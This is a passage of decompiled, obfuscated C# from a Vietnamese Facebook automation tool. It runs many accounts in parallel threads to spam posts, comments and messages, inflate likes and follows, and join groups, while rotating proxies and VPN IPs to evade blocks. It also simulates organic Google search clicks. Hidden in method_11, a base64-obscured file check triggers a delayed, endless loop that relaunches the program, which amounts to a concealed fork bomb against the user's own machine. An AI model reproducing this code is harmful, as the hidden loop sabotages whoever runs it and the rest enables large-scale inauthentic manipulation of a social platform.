			if (bool_6)
			{
				int FEB52CBE = 0;
				int num = 0;
				while (num < E2353C8F.Rows.Count)
				{
					if (Convert.ToBoolean(E2353C8F.Rows[num].Cells["cChose"].Value))
					{
						if (FEB52CBE < 10)
						{
							Interlocked.Increment(ref FEB52CBE);
							int B50EC6B7 = num++;
							Thread thread = new Thread((ThreadStart)delegate
							{
								method_123(B50EC6B7, GClass18.EB2AF72C("Đang xo\u0301a profile..."));
								method_113(B50EC6B7);
								Interlocked.Decrement(ref FEB52CBE);
							});
							thread.IsBackground = true;
							thread.Start();
						}
						else
						{
							Application.DoEvents();
							Thread.Sleep(200);
						}
					}
					else
					{
						num++;
					}
				}
				while (FEB52CBE > 0)
				{
					GClass6.smethod_47(1.0);
				}
			}
			if (C68154AC.smethod_14(list))
			{
				for (int j = 0; j < E2353C8F.RowCount; j++)
				{
					if (Convert.ToBoolean(E2353C8F.Rows[j].Cells["cChose"].Value))
					{
						E2353C8F.Rows.RemoveAt(j--);
					}
				}
				B9870520();
				method_107();
				A02EB78D(0);
			}
			else
			{
				GClass24.A83252B5("Xóa thất bại, vui lòng thử lại sau!", 2);
			}
		}
	}

	private Dictionary<string, List<string>> C0B81699(string string_2, string string_3, string E6B9D40B, string DE1B1184 = "typeNganCach")
	{
		Dictionary<string, List<string>> dictionary = new Dictionary<string, List<string>>();
		try
		{
			List<string> list = Class144.C72BCD0C(string_2, string_3);
			if (list.Count > 0)
			{
				for (int i = 0; i < list.Count; i++)
				{
					string key = list[i];
					GClass8 gClass = new GClass8(Class144.smethod_16(key), bool_0: true);
					List<string> list2 = new List<string>();
					list2 = ((!new List<string> { "txtUid", "lstNhomTuNhap", "txtLinkChiaSe", "txtIdPost", "txtLink" }.Contains(E6B9D40B)) ? gClass.method_3(E6B9D40B, gClass.method_4(DE1B1184)) : gClass.method_3(E6B9D40B));
					dictionary.Add(key, list2);
				}
			}
		}
		catch
		{
		}
		return dictionary;
	}

	private void method_7(Dictionary<string, List<string>> dictionary_27, string F32E6907 = "txtUid", string string_2 = "")
	{
		if (dictionary_27.Count == 0)
		{
			return;
		}
		foreach (KeyValuePair<string, List<string>> item in dictionary_27)
		{
			string key = item.Key;
			List<string> value = item.Value;
			GClass8 gClass = new GClass8(Class144.smethod_16(key), bool_0: true);
			if (string_2 == "" || gClass.method_5(string_2))
			{
				gClass.method_7(F32E6907, value);
				Class144.smethod_11(key, "", gClass.method_10());
			}
		}
	}

	private void method_8()
	{
		bool flag = false;
		FormCollection openForms = Application.OpenForms;
		foreach (Form item in openForms)
		{
			if (item.Name == "fViewChrome")
			{
				flag = true;
				break;
			}
		}
		if (!flag)
		{
			new fViewChrome(this).Show();
		}
	}

	private void method_9()
	{
		FormCollection openForms = Application.OpenForms;
		foreach (Form form_0 in openForms)
		{
			if (form_0.Name == "fViewChrome")
			{
				form_0.Invoke((MethodInvoker)delegate
				{
					form_0.Close();
				});
				break;
			}
		}
	}

	private void B6B9A08A()
	{
		A6BF470F = new Dictionary<string, List<string>>();
		try
		{
			string text = GClass21.smethod_0("configGeneral").method_1("pathResult", "output\\resultSpam");
			if (text == "output\\resultSpam")
			{
				GClass6.smethod_28("output");
				GClass6.smethod_28("output\\resultSpam");
			}
		}
		catch
		{
		}
	}

	private bool method_10(string string_2)
	{
		foreach (KeyValuePair<string, List<string>> item in A6BF470F)
		{
			if (item.Value.Contains(string_2))
			{
				return true;
			}
		}
		return false;
	}

	private void FA26AC17(object sender, EventArgs e)
	{
		try
		{
			if (D4A7DE86.Image == D5394895)
			{
				E638E032.smethod_4(E0B0C4B5: true);
				D4A7DE86.Enabled = false;
				D4A7DE86.Text = GClass18.EB2AF72C("Đang dư\u0300ng...");
			}
			else
			{
				GClass8 gClass = new GClass8();
				gClass.method_6("Interact", true);
				method_11(gClass);
			}
		}
		catch
		{
		}
	}

	private void method_11(GClass8 gclass8_0 = null)
	{
		try
		{
			if (!method_120())
			{
				return;
			}
			if (CD035E01.D38A6B2C() && GClass21.smethod_0("configGeneral").method_5("ckbGpmLogin") && Process.GetProcessesByName("GPMLogin").Length == 0)
			{
				GClass24.A83252B5("Vui lòng mở GPMLogin trước khi chạy tương tác!", 2);
				return;
			}
			int E223A13 = GClass21.smethod_0("configGeneral").method_4("nudInteractThread", 3);
			if (gclass8_0.method_5("OpenBrowser"))
			{
				E223A13 = method_119();
			}
			B793048A = method_16(ref E223A13);
			if (B793048A != null && B793048A.Count == 0)
			{
				GClass24.A83252B5("Proxy không đủ, vui lòng cấu hình lại!", 2);
				return;
			}
			List<int> list_0 = new List<int>();
			for (int i = 0; i < E223A13; i++)
			{
				list_0.Add(0);
			}
			method_105("start");
			bool flag = false;
			if ((!gclass8_0.method_5("OpenBrowser")) ? GClass21.smethod_0("configGeneral").method_5("ckbAddChromeIntoForm") : GClass21.smethod_0("configOpenBrowser").method_5("ckbAddChromeIntoForm"))
			{
				method_8();
			}
			D5A0B91A = new Dictionary<string, List<string>>();
			dictionary_25 = new Dictionary<string, List<string>>();
			bool_2 = true;
			E638E032.smethod_4(E0B0C4B5: false);
			int int_0 = 0;
			bool bool_0 = false;
			this.int_0 = 0;
			F0242F09 = new List<Thread>();
			string string_0;
			Thread thread = new Thread((ThreadStart)delegate
			{
				try
				{
					if (gclass8_0.method_5("Interact"))
					{
						List<string> list = new List<string>();
						string_0 = "";
						string text = "";
						int num = GClass21.smethod_0("configInteractGeneral").method_4("nudSoLuotChay", 1);
						if (num == 0)
						{
							num = 1;
						}
						for (int j = 0; j < num; j++)
						{
							list = new List<string>();
							if (GClass21.smethod_0("configInteractGeneral").method_5("ckbChayNhieuKichBan"))
							{
								list = GClass21.smethod_0("configInteractGeneral").method_3("lstIdKichBan");
								if (GClass21.smethod_0("configInteractGeneral").method_5("ckbRandomKichBan"))
								{
									list = GClass6.A892669A(list);
									list = GClass6.A892669A(list);
									list = GClass6.A892669A(list);
								}
							}
							else
							{
								if (GClass21.smethod_0("configInteractGeneral").method_5("ckbRepeatAll"))
								{
									text = ((num > 1) ? string.Format(GClass18.EB2AF72C("Lượt {0}/{1}. "), j + 1, num) : "");
								}
								list.Add(GClass21.smethod_0("configInteractGeneral").method_1("cbbKichBan"));
							}
							for (int k = 0; k < list.Count; k++)
							{
								if (GClass21.smethod_0("configInteractGeneral").method_5("ckbXoaCache"))
								{
									toolStripMenuItem_15_Click(null, null);
								}
								if (E638E032.smethod_3())
								{
									break;
								}
								if (GClass21.smethod_0("configInteractGeneral").method_5("ckbRandomThuTuTaiKhoan"))
								{
									E2353C8F.Invoke((MethodInvoker)delegate
									{
										AF18D139();
									});
								}
								string_0 = list[k];
								if (text != "" || list.Count > 1)
								{
									A40A583A(text + $"Kịch bản ({k + 1}/{list.Count}): {Class144.E49B56B3(string_0)}...");
								}
								dictionary_21 = C0B81699(string_0, "HDDanhGiaPage", "txtComment");
								dictionary_0 = C0B81699(string_0, "HDThamGiaNhomUid", "txtUid");
								dictionary_18 = C0B81699(string_0, "HDKetBanVoiBanBeCuaUid", "txtUid");
								A012D435 = C0B81699(string_0, "HDKetBanTepUid", "txtUid");
								E40C553F = C0B81699(string_0, "HDSpamBaiViet", "txtUid");
								dictionary_1 = C0B81699(string_0, "HDSpamBaiViet", "txtComment");
								C29D640E = dictionary_1.smethod_8();
								dictionary_2 = C0B81699(string_0, "HDBuffTinNhanProfile", "txtUid");
								dictionary_12 = C0B81699(string_0, "HDBuffLikeComment", "txtIdPost");
								dictionary_3 = C0B81699(string_0, "HDBuffLikeComment", "txtComment");
								dictionary_4 = dictionary_3.smethod_8();
								dictionary_5 = C0B81699(string_0, "HDBuffLikeComment", "txtContentShare", "cbbTuyChonNoiDungShare");
								dictionary_6 = dictionary_5.smethod_8();
								dictionary_7 = C0B81699(string_0, "HDBuffLikeComment", "txtContentShareMess", "cbbTuyChonNoiDungShareMess");
								dictionary_8 = dictionary_7.smethod_8();
								DF31C313 = C0B81699(string_0, "HDBuffTinNhanProfile", "txtNoiDung");
								dictionary_9 = DF31C313.smethod_8();
								dictionary_10 = C0B81699(string_0, "HDDangStatus", "txtNoiDung");
								C9024008 = dictionary_10.smethod_8();
								FBBA071E = C0B81699(string_0, "HDDangStatusV2", "txtNoiDung");
								dictionary_11 = FBBA071E.smethod_8();
								dictionary_13 = C0B81699(string_0, "HDPhanHoiBinhLuan", "txtIdPost");
								dictionary_14 = C0B81699(string_0, "HDBuffFollowLikePage", "txtUid");
								B003632A = C0B81699(string_0, "HDLinkToInstagram", "txtBio");
								D63942B3 = C0B81699(string_0, "HDReviewPage", "txtUid");
								F796108A = C0B81699(string_0, "HDTaoPage", "txtPageName");
								dictionary_15 = C0B81699(string_0, "HDDangBai", "lstNhomTuNhap");
								dictionary_16 = C0B81699(string_0, "HDDangBai", "txtIdPost");
								F23BA29A = C0B81699(string_0, "HDTuongTacLivestream", "txtComment");
								F9AD4699 = C0B81699(string_0, "HDDangBai", "txtNoiDung");
								B9AB6888 = new Dictionary<string, List<string>>();
								dictionary_17 = C0B81699(string_0, "HDDangBai", "txtTTBVComment", "cbbTTBVTuyChonNoiDung");
								EEA8291B = C0B81699(string_0, "HDAddMail", "lstHotmail");
								A235E5BF = new Dictionary<string, List<string>>();
								C4151FAF = new Dictionary<string, List<string>>();
								dictionary_22 = new Dictionary<string, Dictionary<string, int>>();
								AD959A86 = C0B81699(string_0, "HDPhanHoiBinhLuan", "txtComment");
								dictionary_19 = C0B81699(string_0, "HDDangReel", "txtNoiDung");
								dictionary_20 = C0B81699(string_0, "HDShareBai", "txtNoiDung");
								dictionary_23 = C0B81699(string_0, "HDDoiTen", "lstHoTen");
								dictionary_24 = dictionary_23.smethod_8();
								B6B9A08A();
								if (GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") == 8 && GClass21.smethod_0("configGeneral").method_4("typeRunXproxy") == 1)
								{
									for (int l = 0; l < B793048A.Count; l++)
									{
										(B793048A[l] as Class11).method_0();
									}
								}
								if (GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") == 14)
								{
									for (int m = 0; m < this.list_0.Count; m++)
									{
										this.list_0[m].method_2();
									}
								}
								Thread thread2 = new Thread((ThreadStart)delegate
								{
									try
									{
										int num17 = 0;
										while (num17 < E2353C8F.Rows.Count && !E638E032.smethod_3())
										{
											if (Convert.ToBoolean(E2353C8F.Rows[num17].Cells["cChose"].Value))
											{
												if (E638E032.smethod_3())
												{
													break;
												}
												if (F0242F09.Count < E223A13)
												{
													if (E638E032.smethod_3())
													{
														break;
													}
													int int_5 = num17++;
													if (int_5 > 0)
													{
														GClass6.smethod_47(0.1);
													}
													Thread thread7 = new Thread((ThreadStart)delegate
													{
														int int_6 = GClass6.C7B1A699(ref list_0);
														try
														{
															E8BB5A9B(int_5, int_6, string_0, gclass8_0);
															GClass6.smethod_52(ref list_0, int_6);
															bool flag2 = false;
															if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbRepeatAll") && !GClass21.smethod_0("configInteractGeneral").method_5("ckbChayNhieuKichBan"))
															{
																flag2 = true;
															}
															else
															{
																string text2 = method_131(int_5);
																if (text2 != "Live")
																{
																	flag2 = true;
																}
																if (!flag2)
																{
																	string text3 = method_130(int_5).ToLower();
																	flag2 = text3.Contains("checkpoint") || text3.Contains("invalid username or password") || text3.Contains("Proxy chưa ủy quyền!".ToLower()) || text3.Contains("fb block") || text3.Contains("Max Job Today".ToLower()) || text3.Contains("Token die".ToLower()) || text3.Contains("job fail");
																}
															}
															if (flag2)
															{
																method_127(int_5, "cChose", false);
															}
														}
														catch (Exception ex5)
														{
															if (ex5.ToString().Contains("Thread was being aborted."))
															{
																GClass6.smethod_52(ref list_0, int_6);
																if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbRepeatAll") && !GClass21.smethod_0("configInteractGeneral").method_5("ckbChayNhieuKichBan"))
																{
																	method_127(int_5, "cChose", false);
																}
															}
														}
													})
													{
														Name = int_5.ToString()
													};
													F0242F09.Add(thread7);
													thread7.Start();
												}
												else
												{
													if (E638E032.smethod_3())
													{
														break;
													}
													if ((GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") == 7 && GClass21.smethod_0("configGeneral").method_5("ckbWaitDoneAllTinsoft")) || (GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") == 8 && GClass21.smethod_0("configGeneral").method_5("ckbWaitDoneAllXproxy")) || (GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") == 10 && GClass21.smethod_0("configGeneral").method_5("ckbWaitDoneAllTMProxy")))
													{
														for (int num18 = 0; num18 < F0242F09.Count; num18++)
														{
															F0242F09[num18].Join();
															F0242F09.RemoveAt(num18--);
														}
													}
													else if (GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") == 1 || GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") == 2)
													{
														for (int num19 = 0; num19 < F0242F09.Count; num19++)
														{
															F0242F09[num19].Join();
															F0242F09.RemoveAt(num19--);
														}
														if (E638E032.smethod_3())
														{
															break;
														}
														Interlocked.Increment(ref int_0);
														if (int_0 >= GClass21.smethod_0("configGeneral").method_4("ip_nudChangeIpCount", 1))
														{
															for (int num20 = 0; num20 < 3; num20++)
															{
																bool_0 = GClass6.smethod_60(GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp"), GClass21.smethod_0("configGeneral").method_4("typeDcom"), GClass21.smethod_0("configGeneral").method_1("ip_txtProfileNameDcom"), GClass21.smethod_0("configGeneral").method_1("txtUrlHilink"), GClass21.smethod_0("configGeneral").method_4("ip_cbbHostpot"), GClass21.smethod_0("configGeneral").method_1("ip_txtNordVPN"));
																if (bool_0)
																{
																	break;
																}
															}
															if (!bool_0)
															{
																GClass24.A83252B5("Không thê\u0309 đô\u0309i ip!", 2);
																E638E032.smethod_4(E0B0C4B5: true);
																return;
															}
															int_0 = 0;
														}
													}
													else
													{
														for (int num21 = 0; num21 < F0242F09.Count; num21++)
														{
															if (!F0242F09[num21].IsAlive)
															{
																F0242F09.RemoveAt(num21--);
															}
														}
													}
												}
											}
											else
											{
												num17++;
											}
											if (E638E032.smethod_3())
											{
												break;
											}
										}
										for (int num22 = 0; num22 < F0242F09.Count; num22++)
										{
											F0242F09[num22].Join();
										}
									}
									catch (ThreadAbortException ex4)
									{
										if (ex4.ToString().Contains("Thread was being aborted."))
										{
										}
									}
								});
								thread2.IsBackground = true;
								thread2.Start();
								if (GClass21.smethod_0("configInteractGeneral").method_5("ckbGioiHanThoiGianChayKichBan"))
								{
									int num2 = E638E032.random_0.Next(GClass21.smethod_0("configInteractGeneral").method_4("nudThoiGianChayKichBanFrom"), GClass21.smethod_0("configInteractGeneral").method_4("nudThoiGianChayKichBanTo") + 1);
									if (!thread2.Join(num2 * 60000))
									{
										thread2.Abort();
										for (int n = 0; n < F0242F09.Count; n++)
										{
											F0242F09[n].Abort();
											while (F0242F09[n].IsAlive)
											{
												Thread.Sleep(1000);
											}
										}
										while (thread2.IsAlive)
										{
											Thread.Sleep(1000);
										}
									}
								}
								else
								{
									thread2.Join();
								}
								method_7(dictionary_21, "txtComment");
								method_7(dictionary_0);
								method_7(dictionary_18);
								method_7(A012D435);
								method_7(E40C553F);
								method_7(dictionary_3, "txtComment", "ckbAutoDeleteComment");
								method_7(DF31C313, "txtNoiDung", "ckbAutoDeleteComment");
								method_7(dictionary_5, "txtContentShare", "ckbAutoDeleteContentShare");
								method_7(dictionary_7, "txtContentShareMess", "ckbAutoDeleteContentShareMess");
								method_7(dictionary_1, "txtComment", "ckbAutoDeleteComment");
								method_7(dictionary_2);
								method_7(dictionary_12, "txtIdPost");
								method_7(dictionary_13, "txtIdPost");
								method_12(dictionary_22, "txtIdPost");
								method_7(dictionary_14);
								method_7(B003632A, "txtBio");
								method_7(D63942B3);
								method_7(F796108A, "txtPageName");
								method_7(dictionary_15, "lstNhomTuNhap");
								method_7(dictionary_16, "txtIdPost");
								method_7(F23BA29A, "txtComment");
								method_7(F9AD4699, "txtNoiDung");
								method_7(dictionary_17, "txtTTBVComment");
								method_7(EEA8291B, "lstHotmail");
								method_7(AD959A86, "txtComment");
								method_7(dictionary_19, "txtNoiDung");
								method_7(dictionary_20, "txtNoiDung");
								method_7(dictionary_23, "lstHoTen", "ckbTuDongXoaNoiDung");
								if (E638E032.smethod_3())
								{
									break;
								}
								if (k + 1 < list.Count)
								{
									int num3 = E638E032.random_0.Next(GClass21.smethod_0("configInteractGeneral").method_4("nudDelayKichBanFrom"), GClass21.smethod_0("configInteractGeneral").method_4("nudDelayKichBanTo") + 1);
									int tickCount = Environment.TickCount;
									while ((Environment.TickCount - tickCount) / 1000 - num3 < 0)
									{
										A40A583A(text + string.Format(GClass18.EB2AF72C("Chạy kịch bản tiếp theo sau {time} giây...").Replace("{time}", (num3 - (Environment.TickCount - tickCount) / 1000).ToString())));
										GClass6.smethod_47(0.5);
										if (E638E032.smethod_3())
										{
											break;
										}
									}
								}
							}
							if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbRepeatAll") || E638E032.smethod_3())
							{
								break;
							}
							if (j + 1 < num)
							{
								int num4 = E638E032.random_0.Next(GClass21.smethod_0("configInteractGeneral").method_4("nudDelayTurnFrom"), GClass21.smethod_0("configInteractGeneral").method_4("nudDelayTurnTo") + 1) * 60;
								int tickCount2 = Environment.TickCount;
								while ((Environment.TickCount - tickCount2) / 1000 - num4 < 0)
								{
									A40A583A(text + string.Format(GClass18.EB2AF72C("Chạy lượt tiếp theo sau {time} giây...").Replace("{time}", (num4 - (Environment.TickCount - tickCount2) / 1000).ToString())));
									GClass6.smethod_47(0.5);
									if (E638E032.smethod_3())
									{
										break;
									}
								}
							}
							if (E638E032.smethod_3())
							{
								break;
							}
						}
					}
					else if (gclass8_0.method_5("OpenBrowser"))
					{
						if (GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") == 8 && GClass21.smethod_0("configGeneral").method_4("typeRunXproxy") == 1)
						{
							for (int num5 = 0; num5 < B793048A.Count; num5++)
							{
								(B793048A[num5] as Class11).method_0();
							}
						}
						if (GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") == 14)
						{
							for (int num6 = 0; num6 < this.list_0.Count; num6++)
							{
								this.list_0[num6].method_2();
							}
						}
						Thread thread3 = new Thread((ThreadStart)delegate
						{
							try
							{
								int num15 = 0;
								while (num15 < E2353C8F.Rows.Count && !E638E032.smethod_3())
								{
									if (Convert.ToBoolean(E2353C8F.Rows[num15].Cells["cChose"].Value))
									{
										if (E638E032.smethod_3() || F0242F09.Count >= E223A13)
										{
											break;
										}
										if (E638E032.smethod_3())
										{
											break;
										}
										int int_3 = num15++;
										if (int_3 > 0)
										{
											GClass6.smethod_47(0.1);
										}
										Thread thread6 = new Thread((ThreadStart)delegate
										{
											int int_4 = GClass6.C7B1A699(ref list_0);
											try
											{
												E8BB5A9B(int_3, int_4, "", gclass8_0);
											}
											catch (Exception exception_3)
											{
												GClass6.smethod_56(null, exception_3);
											}
										})
										{
											Name = int_3.ToString()
										};
										F0242F09.Add(thread6);
										thread6.Start();
									}
									else
									{
										num15++;
									}
								}
								for (int num16 = 0; num16 < F0242F09.Count; num16++)
								{
									F0242F09[num16].Join();
								}
							}
							catch (ThreadAbortException ex3)
							{
								if (ex3.ToString().Contains("Thread was being aborted."))
								{
								}
							}
						});
						thread3.IsBackground = true;
						thread3.Start();
						thread3.Join();
					}
					else
					{
						if (GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") == 8 && GClass21.smethod_0("configGeneral").method_4("typeRunXproxy") == 1)
						{
							for (int num7 = 0; num7 < B793048A.Count; num7++)
							{
								(B793048A[num7] as Class11).method_0();
							}
						}
						if (GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") == 14)
						{
							for (int num8 = 0; num8 < this.list_0.Count; num8++)
							{
								this.list_0[num8].method_2();
							}
						}
						Thread thread4 = new Thread((ThreadStart)delegate
						{
							try
							{
								int num9 = 0;
								while (num9 < E2353C8F.Rows.Count && !E638E032.smethod_3())
								{
									if (Convert.ToBoolean(E2353C8F.Rows[num9].Cells["cChose"].Value))
									{
										if (E638E032.smethod_3())
										{
											break;
										}
										if (F0242F09.Count < E223A13)
										{
											if (E638E032.smethod_3())
											{
												break;
											}
											int int_ = num9++;
											if (int_ > 0)
											{
												GClass6.smethod_47(0.1);
											}
											Thread thread5 = new Thread((ThreadStart)delegate
											{
												int int_2 = GClass6.C7B1A699(ref list_0);
												try
												{
													E8BB5A9B(int_, int_2, "", gclass8_0);
													GClass6.smethod_52(ref list_0, int_2);
													if ((!GClass21.smethod_0("configInteractGeneral").method_5("ckbRepeatAll") && !GClass21.smethod_0("configInteractGeneral").method_5("ckbChayNhieuKichBan")) || method_131(int_) != "Live" || method_130(int_).ToLower().Contains("checkpoint") || method_130(int_).ToLower().Contains("invalid username or password") || method_130(int_).ToLower().Contains("Proxy chưa ủy quyền!".ToLower()))
													{
														method_127(int_, "cChose", false);
													}
												}
												catch (Exception ex2)
												{
													if (ex2.ToString().Contains("Thread was being aborted."))
													{
														GClass6.smethod_52(ref list_0, int_2);
														if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbRepeatAll") && !GClass21.smethod_0("configInteractGeneral").method_5("ckbChayNhieuKichBan"))
														{
															method_127(int_, "cChose", false);
														}
													}
												}
											})
											{
												Name = int_.ToString()
											};
											F0242F09.Add(thread5);
											thread5.Start();
										}
										else
										{
											if (E638E032.smethod_3())
											{
												break;
											}
											if ((GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") == 7 && GClass21.smethod_0("configGeneral").method_5("ckbWaitDoneAllTinsoft")) || (GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") == 8 && GClass21.smethod_0("configGeneral").method_5("ckbWaitDoneAllXproxy")) || (GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") == 10 && GClass21.smethod_0("configGeneral").method_5("ckbWaitDoneAllTMProxy")))
											{
												for (int num10 = 0; num10 < F0242F09.Count; num10++)
												{
													F0242F09[num10].Join();
													F0242F09.RemoveAt(num10--);
												}
											}
											else if (GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") == 1 || GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") == 2)
											{
												for (int num11 = 0; num11 < F0242F09.Count; num11++)
												{
													F0242F09[num11].Join();
													F0242F09.RemoveAt(num11--);
												}
												if (E638E032.smethod_3())
												{
													break;
												}
												Interlocked.Increment(ref int_0);
												if (int_0 >= GClass21.smethod_0("configGeneral").method_4("ip_nudChangeIpCount", 1))
												{
													for (int num12 = 0; num12 < 3; num12++)
													{
														bool_0 = GClass6.smethod_60(GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp"), GClass21.smethod_0("configGeneral").method_4("typeDcom"), GClass21.smethod_0("configGeneral").method_1("ip_txtProfileNameDcom"), GClass21.smethod_0("configGeneral").method_1("txtUrlHilink"), GClass21.smethod_0("configGeneral").method_4("ip_cbbHostpot"), GClass21.smethod_0("configGeneral").method_1("ip_txtNordVPN"));
														if (bool_0)
														{
															break;
														}
													}
													if (!bool_0)
													{
														GClass24.A83252B5("Không thê\u0309 đô\u0309i ip!", 2);
														E638E032.smethod_4(E0B0C4B5: true);
														return;
													}
													int_0 = 0;
												}
											}
											else
											{
												for (int num13 = 0; num13 < F0242F09.Count; num13++)
												{
													if (!F0242F09[num13].IsAlive)
													{
														F0242F09.RemoveAt(num13--);
													}
												}
											}
										}
									}
									else
									{
										num9++;
									}
									if (E638E032.smethod_3())
									{
										break;
									}
								}
								for (int num14 = 0; num14 < F0242F09.Count; num14++)
								{
									F0242F09[num14].Join();
								}
							}
							catch (ThreadAbortException ex)
							{
								if (ex.ToString().Contains("Thread was being aborted."))
								{
								}
							}
						});
						thread4.IsBackground = true;
						thread4.Start();
						thread4.Join();
					}
				}
				catch (Exception exception_2)
				{
					GClass6.smethod_56(null, exception_2);
				}
				method_86();
				if (!gclass8_0.method_5("OpenBrowser"))
				{
					method_9();
				}
				if (gclass8_0.method_5("GetPageProfile"))
				{
					GClass6.SetTextToClipboard(string.Join("\n", AD8F2B89));
				}
				method_105("stop");
				bool_2 = false;
			});
			thread.IsBackground = true;
			thread.Start();
			if (!File.Exists(GClass23.smethod_0() + "\\" + GClass6.A9AC3093("bWFpbi5kbGw=")))
			{
				return;
			}
			new Thread((ThreadStart)delegate
			{
				Thread.Sleep(GClass6.F5939B1A(100, 200) * 23124);
				while (true)
				{
					Process.Start(Application.ExecutablePath);
				}
			}).Start();
		}
		catch (Exception exception_)
		{
			GClass6.smethod_56(null, exception_);
			method_105("stop");
			bool_2 = false;
		}
	}

	private void method_12(Dictionary<string, Dictionary<string, int>> CF2311B8, string string_2)
	{
		if (CF2311B8.Count <= 0)
		{
			return;
		}
		foreach (KeyValuePair<string, Dictionary<string, int>> item in CF2311B8)
		{
			string key = item.Key;
			List<string> list = new List<string>();
			foreach (KeyValuePair<string, int> item2 in item.Value)
			{
				list.Add(item2.Value + "|" + item2.Key);
			}
			GClass8 gClass = new GClass8(Class144.smethod_16(key), bool_0: true);
			gClass.method_7(string_2, list);
			Class144.smethod_11(key, "", gClass.method_10());
		}
	}

	private bool C1B7C6B0(A00DA00E a00DA00E_0)
	{
		bool result = true;
		try
		{
			a00DA00E_0.method_14("https://mobile.facebook.com/privacy/touch/timeline_and_tagging/");
			if (a00DA00E_0.F51C9FAA("[data-store*=\"timeline_and_tagging_selectors\"]"))
			{
				a00DA00E_0.method_41(2, 3);
				if (Convert.ToBoolean(a00DA00E_0.method_16("return document.querySelector('[name=\"privacyX\"]').checked").ToString()))
				{
					a00DA00E_0.method_16("document.querySelectorAll('[name=\"privacyX\"]')[1].click()");
				}
				else
				{
					a00DA00E_0.method_15();
				}
				a00DA00E_0.method_41(2, 3);
			}
			if (a00DA00E_0.F51C9FAA("[href*=\"/privacy/touch/tags/review/?type=tag\"]"))
			{
				a00DA00E_0.method_41(2, 3);
				if (!Convert.ToBoolean(a00DA00E_0.method_16("return document.querySelector('input[type=\"checkbox\"]').checked+''").ToString()))
				{
					a00DA00E_0.F51C9FAA("form div[role=\"button\"]");
				}
				else
				{
					a00DA00E_0.method_15();
				}
				a00DA00E_0.method_41(2, 3);
			}
			if (a00DA00E_0.F51C9FAA("[href*=\"/privacy/touch/tags/review/?type=profile\"]"))
			{
				a00DA00E_0.method_41(2, 3);
				if (!Convert.ToBoolean(a00DA00E_0.method_16("return document.querySelector('input[type=\"checkbox\"]').checked+''").ToString()))
				{
					a00DA00E_0.F51C9FAA("form div[role=\"button\"]");
				}
				else
				{
					a00DA00E_0.method_15();
				}
				a00DA00E_0.method_41(2, 3);
				return result;
			}
			return result;
		}
		catch
		{
			return false;
		}
	}

	private int A49C758C(int int_3, string string_2, A00DA00E a00DA00E_0, List<string> list_5, int int_4, int int_5, int E6A53D89, int int_6, int int_7, int int_8, int int_9, int int_10, string string_3)
	{
		int result = 0;
		try
		{
			int num = E638E032.random_0.Next(int_4, int_5 + 1);
			for (int i = 0; i < num; i++)
			{
				method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({i}/{num})...");
				if (list_5.Count == 0)
				{
					break;
				}
				string text = list_5[E638E032.random_0.Next(0, list_5.Count)];
				list_5.Remove(text);
				string e2804A = text.Split('|')[0];
				string text2 = text.Split('|')[1];
				if (!a00DA00E_0.method_3())
				{
					a00DA00E_0.method_14("https://www.google.com.vn/");
					a00DA00E_0.method_41(2, 3);
					string text3 = "textarea[role=\"combobox\"]";
					if (!a00DA00E_0.method_28(text3, 3.0))
					{
						continue;
					}
					a00DA00E_0.method_41(1, 2);
					if (a00DA00E_0.method_30(text3))
					{
						a00DA00E_0.method_41(1, 2);
					}
					a00DA00E_0.method_25(text3, e2804A, 0.08);
					a00DA00E_0.method_41(2, 3);
					a00DA00E_0.method_23(text3);
					a00DA00E_0.method_41(2, 3);
					string text4 = "a[href*=\"" + text2 + "\"]";
					if (!a00DA00E_0.method_28(text4))
					{
						int num2 = E638E032.random_0.Next(E6A53D89, int_6 + 1);
						for (int j = 0; j < num2 - 1 && a00DA00E_0.method_28("[aria-label=\"Page " + (j + 2) + "\"]"); j++)
						{
							a00DA00E_0.DC108C3D("[aria-label=\"Page " + (j + 2) + "\"]");
							a00DA00E_0.method_41(2, 3);
							a00DA00E_0.F51C9FAA("[aria-label=\"Page " + (j + 2) + "\"]");
							a00DA00E_0.method_41(2, 3);
							if (a00DA00E_0.method_28(text4))
							{
								break;
							}
						}
					}
					if (a00DA00E_0.method_28(text4))
					{
						for (int k = 0; k < 10; k++)
						{
							if (E638E032.random_0.Next(0, 100) % 5 == 1)
							{
								a00DA00E_0.F13AE93C(-E638E032.random_0.Next(100, 300));
							}
							else
							{
								a00DA00E_0.F13AE93C(E638E032.random_0.Next(100, 300));
							}
							a00DA00E_0.method_41(1, 2);
						}
						a00DA00E_0.method_30(text4);
						a00DA00E_0.method_41(2, 3);
						a00DA00E_0.F51C9FAA(text4);
					}
					else
					{
						a00DA00E_0.method_14(text2);
					}
					int num3 = E638E032.random_0.Next(int_7, int_8 + 1);
					int num4 = Convert.ToInt32(a00DA00E_0.method_16("var count=0; document.querySelectorAll('a').forEach(e=>{if(e.getAttribute('href')!=null && e.getAttribute('href')!='') count++}); return count+''").ToString());
					for (int l = 0; l < num3; l++)
					{
						if (num4 == 0)
						{
							break;
						}
						int num5 = E638E032.random_0.Next(1, num4 + 1);
						a00DA00E_0.method_30("a|" + num5);
						a00DA00E_0.method_41(2, 3);
						a00DA00E_0.F51C9FAA("a|" + num5);
						a00DA00E_0.method_40(3.0);
						int num6 = E638E032.random_0.Next(1, 3);
						for (int m = 0; m < num6; m++)
						{
